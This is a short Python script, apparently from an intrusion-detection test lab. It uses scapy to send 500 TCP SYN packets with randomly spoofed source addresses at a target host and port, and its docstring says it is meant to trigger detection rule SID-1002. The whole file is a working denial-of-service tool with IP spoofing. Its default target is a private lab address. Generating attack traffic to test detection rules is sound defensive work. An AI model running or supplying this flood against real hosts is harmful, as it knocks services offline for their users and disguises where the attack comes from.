"""
attacks/syn_flood.py — inondation SYN (DoS) contre un service.
Usage : sudo python attacks/syn_flood.py 192.168.56.20 80
Déclenche SID-1002 (SYN-Flood). IP source aléatoire (spoofing).
"""
import random
import sys
from scapy.all import IP, TCP, send, conf

conf.verb = 0


def flood(target, port, count=500):
    print(f"[syn-flood] {count} SYN vers {target}:{port}")
    for _ in range(count):
        src = ".".join(str(random.randint(1, 254)) for _ in range(4))
        pkt = IP(src=src, dst=target) / TCP(sport=random.randint(1024, 65535),
                                            dport=port, flags="S")
        send(pkt)
    print("[syn-flood] terminé")


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "192.168.56.20"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 80
    flood(target, port)
